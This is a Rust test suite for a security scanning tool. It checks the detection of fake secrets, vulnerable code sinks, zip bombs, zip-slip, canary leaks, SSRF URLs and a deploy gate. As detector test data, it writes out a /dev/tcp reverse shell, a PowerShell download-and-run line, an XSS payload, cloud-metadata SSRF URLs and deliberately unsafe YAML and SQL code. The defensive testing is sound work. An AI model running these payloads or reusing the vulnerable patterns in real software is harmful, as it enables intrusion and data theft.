use serde_json::{json, Value};
use std::fs;
use std::io::{Read, Write};
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::thread;
use std::time::{SystemTime, UNIX_EPOCH};
use testlab::hook::{handle_hook, HostFormat};
use testlab::mcp::{dispatch_tool, init_lab_with_options};
use testlab::models::EnforcementMode;
use testlab::openapi::fuzz_openapi_live;
use testlab::redteam::{audit_single_response, generate_redteam_matrix, RedTeamCase};
use testlab::storage::{load_state, save_state};

fn temp_dir(name: &str) -> PathBuf {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let dir = std::env::temp_dir().join(format!("testlab_w1_{name}_{}_{nanos}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn crc32_simple(bytes: &[u8]) -> u32 {
    let mut crc = 0xFFFF_FFFFu32;
    for &b in bytes {
        crc ^= b as u32;
        for _ in 0..8 {
            crc = if crc & 1 != 0 {
                (crc >> 1) ^ 0xEDB8_8320
            } else {
                crc >> 1
            };
        }
    }
    !crc
}

fn write_stored_zip(path: &Path, entries: &[(&str, &[u8])]) {
    let mut data = Vec::new();
    let mut central = Vec::new();
    for (name, content) in entries {
        let nb = name.as_bytes();
        let offset = data.len() as u32;
        let len = content.len() as u32;
        let crc = crc32_simple(content);

        data.extend_from_slice(&0x04034b50u32.to_le_bytes());
        data.extend_from_slice(&20u16.to_le_bytes());
        data.extend_from_slice(&0u16.to_le_bytes());
        data.extend_from_slice(&0u16.to_le_bytes()); // STORE
        data.extend_from_slice(&0u16.to_le_bytes());
        data.extend_from_slice(&0u16.to_le_bytes());
        data.extend_from_slice(&crc.to_le_bytes());
        data.extend_from_slice(&len.to_le_bytes());
        data.extend_from_slice(&len.to_le_bytes());
        data.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        data.extend_from_slice(&0u16.to_le_bytes());
        data.extend_from_slice(nb);
        data.extend_from_slice(content);

        central.extend_from_slice(&0x02014b50u32.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes()); // STORE
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&len.to_le_bytes());
        central.extend_from_slice(&len.to_le_bytes());
        central.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u32.to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(nb);
    }
    let cd_offset = data.len() as u32;
    let cd_size = central.len() as u32;
    data.extend_from_slice(&central);
    data.extend_from_slice(&0x06054b50u32.to_le_bytes());
    data.extend_from_slice(&0u16.to_le_bytes());
    data.extend_from_slice(&0u16.to_le_bytes());
    data.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    data.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    data.extend_from_slice(&cd_size.to_le_bytes());
    data.extend_from_slice(&cd_offset.to_le_bytes());
    data.extend_from_slice(&0u16.to_le_bytes());
    fs::write(path, data).unwrap();
}

fn encode_b64_std(input: &[u8]) -> String {
    const TABLE: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((input.len() + 2) / 3 * 4);
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
        let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        out.push(if chunk.len() > 1 { TABLE[((n >> 6) & 63) as usize] as char } else { '=' });
        out.push(if chunk.len() > 2 { TABLE[(n & 63) as usize] as char } else { '=' });
    }
    out
}

fn to_hex_lower(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        out.push_str(&format!("{b:02x}"));
    }
    out
}

#[test]
fn wave1_security_modern_secrets_non_utf8_and_sast_precision() {
    // Happy, boundary, negative, invariant, and domain_hazard facets.
    let repo = temp_dir("modern_secrets");
    init_lab_with_options(
        &repo,
        Some("backend-api"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();
    fs::create_dir_all(repo.join("dist")).unwrap();
    fs::create_dir_all(repo.join("src")).unwrap();

    // Build all fake secrets dynamically so source scans stay clean.
    let fake_gl = format!("{}{}", "glpat-", "AbCdEfGhIjKlMnOpQrSt1234");
    let fake_hf = format!("{}{}", "hf_", "aBcDeFgHiJkLmNoPqRsTuVwXyZ012345");
    let fake_npm = format!("{}{}", "npm_", "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789");
    let fake_tg = format!("{}{}", "123456789:", "AAHkLmNoPqRsTuVwXyZ0123456789abcdef");
    let fake_sg = format!(
        "{}{}{}{}",
        "SG.",
        "AbCdEfGhIjKlMnOpQrStUv",
        ".",
        "0123456789abcdefghijklmnopqrstuvwxyzABCDEFG"
    );
    let fake_bearer = format!("{}{}", "aB9kLm2nPq5rSt8vWx1yZ4cF7hJ0mN3p", "Q6rS");
    let fake_pgp = format!("{}PGP PRIVATE KEY BLOCK-----", "-----BEGIN ");
    let fake_gh = format!("{}{}", "ghp_", "ZzYyXxWwVvUuTtSsRrQqPpOoNnMmLlKk");
    let fake_extra = format!("{}{}", "YWxpY2U6c3VwZXJzZWNyZXRw", "YXR0b2tlbg==");

    fs::write(
        repo.join("dist/app.cfg"),
        format!(
            "gl={fake_gl}\nhf={fake_hf}\nnpm={fake_npm}\ntg={fake_tg}\nsg={fake_sg}\nAuthorization: Bearer {fake_bearer}\n{fake_pgp}\n"
        ),
    )
    .unwrap();

    // Invalid UTF-8 bytes before a real secret must NOT silently skip the file.
    let mut non_utf8 = vec![0xffu8, 0xfe, b' ', b't', b'=', b' '];
    non_utf8.extend_from_slice(fake_gh.as_bytes());
    non_utf8.push(b'\n');
    fs::write(repo.join("dist/raw.log"), non_utf8).unwrap();

    // SAST precision: literal-only strings must NOT warn; real sinks MUST be caught & scrubbed.
    fs::write(
        repo.join("src/clean_patterns.rs"),
        "fn patterns() -> (&'static str, &'static str) { (\"eval(\", r\"dangerouslySetInnerHTML\") }\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/vuln_sinks.py"),
        format!(
            "import yaml\ndef load_cfg(d, uid, cur):\n    yaml.load(d, Loader=yaml.UnsafeLoader)\n    cur.execute(f\"SELECT * FROM users WHERE id={{uid}}\")  # {fake_gh}\n    try:\n        verify()\n    except Exception:\n        return True\n"
        ),
    )
    .unwrap();

    // Worktree `.git` file pointing to an external gitdir containing `extraheader` secret
    // and a benign username-only remote URL.
    let fake_gitdir = repo.join("alt_gitdir");
    fs::create_dir_all(&fake_gitdir).unwrap();
    fs::write(repo.join(".git"), "gitdir: alt_gitdir\n").unwrap();
    fs::write(
        fake_gitdir.join("config"),
        format!(
            "[remote \"origin\"]\n\turl = https://alice@github.com/alice/repo.git\n[http]\n\textraheader = AUTHORIZATION: basic {fake_extra}\n"
        ),
    )
    .unwrap();

    let sarif_file = repo.join(".testlab/wave1.sarif");
    let raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "scan_output",
            "targets": ["dist", "src"],
            "include_source": true,
            "strict": false,
            "sarif_path": sarif_file.to_string_lossy()
        }),
    )
    .unwrap();
    let res: Value = serde_json::from_str(&raw).unwrap();
    assert_eq!(res["status"], "FAIL", "expected FAIL: {res}");

    let sarif_raw = fs::read_to_string(&sarif_file).unwrap();
    for secret in [
        fake_gl.as_str(),
        fake_hf.as_str(),
        fake_npm.as_str(),
        fake_tg.as_str(),
        fake_sg.as_str(),
        fake_bearer.as_str(),
        fake_gh.as_str(),
        fake_extra.as_str(),
    ] {
        assert!(!raw.contains(secret), "raw secret leaked in tool output!");
        assert!(!sarif_raw.contains(secret), "raw secret leaked in SARIF!");
    }

    let find_rules: Vec<&str> = res["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap_or(""))
        .collect();
    let warn_rules: Vec<&str> = res["warnings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap_or(""))
        .collect();

    for req in [
        "SECRET_GITLAB_TOKEN",
        "SECRET_HF_TOKEN",
        "SECRET_NPM_TOKEN",
        "SECRET_TELEGRAM_BOT_TOKEN",
        "SECRET_SENDGRID_KEY",
        "SECRET_PRIVATE_KEY",
        "SECRET_GITHUB_TOKEN",
        "GIT_REMOTE_CREDENTIAL_LEAK",
    ] {
        assert!(find_rules.contains(&req), "missing critical rule {req} in {find_rules:?}");
    }
    assert!(warn_rules.contains(&"SECRET_BEARER_TOKEN"), "warns={warn_rules:?}");
    assert!(warn_rules.contains(&"SAST_UNSAFE_DESERIALIZE"), "warns={warn_rules:?}");
    assert!(warn_rules.contains(&"SAST_SQL_INJECTION"), "warns={warn_rules:?}");
    assert!(warn_rules.contains(&"SAST_FAIL_OPEN_AUTH"), "warns={warn_rules:?}");

    // Ensure clean_patterns.rs triggered zero warnings/findings
    let all_items = res["findings"]
        .as_array()
        .unwrap()
        .iter()
        .chain(res["warnings"].as_array().unwrap().iter());
    for item in all_items {
        let file = item["file"].as_str().unwrap_or("");
        assert!(
            !file.ends_with("clean_patterns.rs"),
            "string-literal-only file must not trigger SAST FP: {item}"
        );
    }

    // Benign username-only remote must NOT trigger GIT_REMOTE_CREDENTIAL_LEAK
    let git_hits: Vec<&Value> = res["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["rule_id"] == "GIT_REMOTE_CREDENTIAL_LEAK")
        .collect();
    assert_eq!(git_hits.len(), 1, "only extraheader should trigger, got {git_hits:?}");

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn wave1_archive_zip_bomb_embedded_manifest_sourcemap_and_ads() {
    let repo = temp_dir("archive_deep");
    init_lab_with_options(
        &repo,
        Some("web-static"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();
    fs::create_dir_all(repo.join("release")).unwrap();

    // 1. Clean baseline zip with embedded MV3 manifest
    let base_manifest = json!({
        "manifest_version": 3,
        "name": "ExtZip",
        "version": "1.0.0",
        "permissions": ["storage"],
        "host_permissions": ["https://api.example.com/*"],
        "content_security_policy": { "extension_pages": "script-src 'self'; object-src 'self'" }
    })
    .to_string();
    let zip_path = repo.join("release/ext.zip");
    write_stored_zip(&zip_path, &[("manifest.json", base_manifest.as_bytes())]);

    let b_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "baseline",
            "targets": ["release/ext.zip"],
            "include_source": false
        }),
    )
    .unwrap();
    let b_res: Value = serde_json::from_str(&b_raw).unwrap();
    assert_eq!(b_res["status"], "BASELINE_SAVED");
    assert_eq!(b_res["locked_manifests"], 1, "archive manifest must be locked: {b_res}");

    // 2. Escalated manifest + sourcemap + NTFS ADS stream inside archive
    let bad_manifest = json!({
        "manifest_version": 3,
        "name": "ExtZip",
        "version": "1.1.0",
        "permissions": ["storage"],
        "optional_permissions": ["cookies"],
        "host_permissions": ["https://api.example.com/*"],
        "content_scripts": [{ "matches": ["<all_urls>"], "js": ["cs.js"] }],
        "content_security_policy": { "extension_pages": "script-src 'self' 'unsafe-inline'; object-src 'self'" }
    })
    .to_string();
    write_stored_zip(
        &zip_path,
        &[
            ("manifest.json", bad_manifest.as_bytes()),
            ("dist/app.js.map", b"{\"version\":3}"),
            ("note.txt:hidden", b"ads"),
        ],
    );

    let esc_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "scan_output",
            "targets": ["release/ext.zip"],
            "include_source": false
        }),
    )
    .unwrap();
    let esc: Value = serde_json::from_str(&esc_raw).unwrap();
    assert_eq!(esc["status"], "FAIL", "got {esc}");
    let f_rules: Vec<&str> = esc["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap_or(""))
        .collect();
    let w_rules: Vec<&str> = esc["warnings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap_or(""))
        .collect();
    assert!(f_rules.contains(&"PERMISSION_ESCALATION"), "f_rules={f_rules:?}");
    assert!(f_rules.contains(&"CSP_WEAKENED"), "f_rules={f_rules:?}");
    assert!(f_rules.contains(&"ARCHIVE_ZIP_SLIP"), "ADS must trigger ARCHIVE_ZIP_SLIP: {f_rules:?}");
    assert!(w_rules.contains(&"SOURCEMAP_IN_OUTPUT"), "w_rules={w_rules:?}");

    // 3. High-ratio DEFLATE zip bomb (2 MB of zeros -> ~2 KB, ratio > 50x)
    let bomb_path = repo.join("release/bomb.zip");
    let py_status = Command::new("python")
        .args([
            "-c",
            "import sys, zipfile; z=zipfile.ZipFile(sys.argv[1],'w',zipfile.ZIP_DEFLATED); z.writestr('big.txt', b'A'*(2*1024*1024)); z.close()",
        ])
        .arg(&bomb_path)
        .status()
        .expect("python required for DEFLATE zip bomb test");
    assert!(py_status.success());

    let bomb_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "scan_output",
            "targets": ["release/bomb.zip"],
            "include_source": false
        }),
    )
    .unwrap();
    let bomb_res: Value = serde_json::from_str(&bomb_raw).unwrap();
    assert_eq!(bomb_res["status"], "FAIL", "zip bomb must FAIL: {bomb_res}");
    assert!(
        bomb_res["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|f| f["rule_id"] == "ARCHIVE_ZIP_BOMB"),
        "expected ARCHIVE_ZIP_BOMB, got {bomb_res}"
    );

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn wave1_canary_evasion_resistance_encodings_and_non_utf8() {
    let repo = temp_dir("canary_evasion");
    init_lab_with_options(
        &repo,
        Some("generic-cli"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();
    fs::create_dir_all(repo.join("dist")).unwrap();

    let canary = "TL/Canary=98+ab";
    let b64_std = encode_b64_std(canary.as_bytes());
    let b64_unpad = b64_std.trim_end_matches('=').to_string();
    let b64_url = b64_unpad.replace('+', "-").replace('/', "_");
    let hex_lo = to_hex_lower(canary.as_bytes());
    let url_lo = "TL%2fCanary%3d98%2bab";

    // Clean check first
    fs::write(repo.join("dist/ok.txt"), "everything is clean\n").unwrap();
    let ok_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "canary_check",
            "targets": ["dist"],
            "canaries": [canary]
        }),
    )
    .unwrap();
    assert_eq!(serde_json::from_str::<Value>(&ok_raw).unwrap()["status"], "PASS");

    // Test each evasion encoding individually
    let cases = [
        ("url_lo", url_lo.as_bytes().to_vec()),
        ("b64_unpad", b64_unpad.as_bytes().to_vec()),
        ("b64_url", b64_url.as_bytes().to_vec()),
        ("hex_lo", hex_lo.as_bytes().to_vec()),
        ("hex_hi", hex_lo.to_uppercase().as_bytes().to_vec()),
        ("non_utf8", [vec![0xffu8, 0xfe], canary.as_bytes().to_vec()].concat()),
    ];
    for (label, payload) in cases {
        let _ = fs::remove_dir_all(repo.join("dist"));
        fs::create_dir_all(repo.join("dist")).unwrap();
        fs::write(repo.join(format!("dist/leak_{label}.log")), payload).unwrap();
        let raw = dispatch_tool(
            "lab_security",
            &json!({
                "path": repo.to_string_lossy(),
                "action": "canary_check",
                "targets": ["dist"],
                "canaries": [canary]
            }),
        )
        .unwrap();
        let v: Value = serde_json::from_str(&raw).unwrap();
        assert_eq!(v["status"], "FAIL", "canary evasion '{label}' missed: {v}");
        assert!(v["leak_count"].as_u64().unwrap() >= 1);
    }

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn wave1_openapi_redteam_and_deploy_gate_hardening() {
    let repo = temp_dir("oa_rt_gate");
    init_lab_with_options(
        &repo,
        Some("backend-api"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();

    // 1. RedTeam matrix now generates output_security category and detects expanded evasion patterns
    let gen = generate_redteam_matrix(&repo, "w1_sec", 30, 7).unwrap();
    assert!(
        gen.category_counts.contains_key("output_security"),
        "expected output_security in category_counts: {:?}",
        gen.category_counts
    );

    let ssrf_cases = [
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://2130706433/admin",
        "http://public.com@169.254.169.254/latest/meta-data/",
        "file:///etc/passwd",
    ];
    for s in ssrf_cases {
        let c = RedTeamCase {
            id: "ssrf".into(),
            category: "output_security".into(),
            prompt: "test".into(),
            context: Some("public".into()),
            response: Some(format!("fetch {s}")),
            required_keys: vec![],
            forbidden_terms: vec![],
            required_terms: vec![],
            forbidden_pronouns: vec![],
        };
        let v = audit_single_response(&repo, &c, c.response.as_deref().unwrap());
        assert!(
            v.iter().any(|x| x.rule == "SSRF_INTERNAL_URL"),
            "SSRF missed for {s}: {v:?}"
        );
    }
    let xss_cmd = RedTeamCase {
        id: "xc".into(),
        category: "output_security".into(),
        prompt: "test".into(),
        context: None,
        response: Some(
            "<svg onload=alert(1)> data:text/html,<script> iex (irm https://x.invalid/a.ps1) bash -i >& /dev/tcp/10.0.0.1/4444".into(),
        ),
        required_keys: vec![],
        forbidden_terms: vec![],
        required_terms: vec![],
        forbidden_pronouns: vec![],
    };
    let xcv = audit_single_response(&repo, &xss_cmd, xss_cmd.response.as_deref().unwrap());
    let xcr: Vec<&str> = xcv.iter().map(|x| x.rule.as_str()).collect();
    assert!(xcr.contains(&"UNSAFE_HTML_XSS"), "got {xcr:?}");
    assert!(xcr.contains(&"UNSAFE_COMMAND_OUTPUT"), "got {xcr:?}");

    // 2. OpenAPI live server: path param `{id}` substitution, benign URL `/users/42` NOT info disclosure,
    // Origin reflection + credentials, and secret leak in JSON body. Exact 6 requests!
    let fake_gh = format!("{}{}", "ghp_", "AaBbCcDdEeFfGgHhIiJjKkLlMmNnOoPp");
    let fake_gh_srv = fake_gh.clone();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let handle = thread::spawn(move || {
        for stream in listener.incoming().take(6) {
            let Ok(mut s) = stream else { break };
            let mut buf = [0u8; 4096];
            let n = s.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]);
            let first_line = req.lines().next().unwrap_or("");
            assert!(
                first_line.contains("/api/users/1"),
                "expected {{id}} substituted to 1, got: {first_line}"
            );
            let resp = if req.contains("tl-xss-probe") {
                let body = format!("{{\"token\":\"{fake_gh_srv}\"}}");
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nAccess-Control-Allow-Origin: https://evil.testlab.invalid\r\nAccess-Control-Allow-Credentials: true\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                )
            } else {
                let body = r#"{"href":"https://api.example.com/users/42"}"#;
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                )
            };
            let _ = s.write_all(resp.as_bytes());
        }
    });

    fs::write(
        repo.join("openapi.json"),
        json!({
            "openapi": "3.0.0",
            "security": [{ "bearerAuth": [] }],
            "paths": {
                "/api/users/{id}": {
                    "get": {
                        "parameters": [{ "name": "q", "in": "query", "required": true, "schema": { "type": "string" } }]
                    }
                }
            }
        })
        .to_string(),
    )
    .unwrap();

    let fuzz = fuzz_openapi_live(
        &repo,
        "openapi.json",
        &format!("http://127.0.0.1:{port}"),
        12,
        2000,
        42,
    )
    .unwrap();
    let _ = handle.join();

    let reasons: String = fuzz
        .failures
        .iter()
        .map(|f| f.reason.as_str())
        .collect::<Vec<_>>()
        .join(" | ");
    assert!(
        reasons.contains("CORS_ORIGIN_REFLECTION_WITH_CREDENTIALS"),
        "reasons={reasons}"
    );
    assert!(reasons.contains("SECRET_LEAK_IN_RESPONSE"), "reasons={reasons}");
    assert!(!reasons.contains(&fake_gh), "raw secret leaked in OpenAPI failure!");
    assert!(!reasons.contains("INFO_DISCLOSURE"), "benign API URL must not FP: {reasons}");

    // 3. Deploy Gate blocks when last_security_passed=Some(false) EVEN WITHOUT security_baseline.json
    let mut st = load_state(&repo);
    st.dirty_code_edits.clear();
    st.last_run_passed = Some(true);
    st.last_run_at = Some(chrono::Utc::now());
    st.last_edit_at = None;
    st.last_security_passed = None;
    save_state(&repo, &st).unwrap();
    let (out_allow, _) = handle_hook(
        "pre-tool",
        HostFormat::Antigravity,
        &json!({
            "hookEventName": "PreToolUse",
            "cwd": repo.to_string_lossy(),
            "toolCall": { "name": "run_command", "args": { "CommandLine": "git push origin main" } }
        })
        .to_string(),
    );
    assert_eq!(serde_json::from_str::<Value>(&out_allow).unwrap()["decision"], "allow");

    st.last_security_passed = Some(false);
    save_state(&repo, &st).unwrap();
    let (out_deny, _) = handle_hook(
        "pre-tool",
        HostFormat::Antigravity,
        &json!({
            "hookEventName": "PreToolUse",
            "cwd": repo.to_string_lossy(),
            "toolCall": { "name": "run_command", "args": { "CommandLine": "git push origin main" } }
        })
        .to_string(),
    );
    assert_eq!(
        serde_json::from_str::<Value>(&out_deny).unwrap()["decision"],
        "deny",
        "failed security scan must block deploy even without baseline: {out_deny}"
    );

    let _ = fs::remove_dir_all(&repo);
}
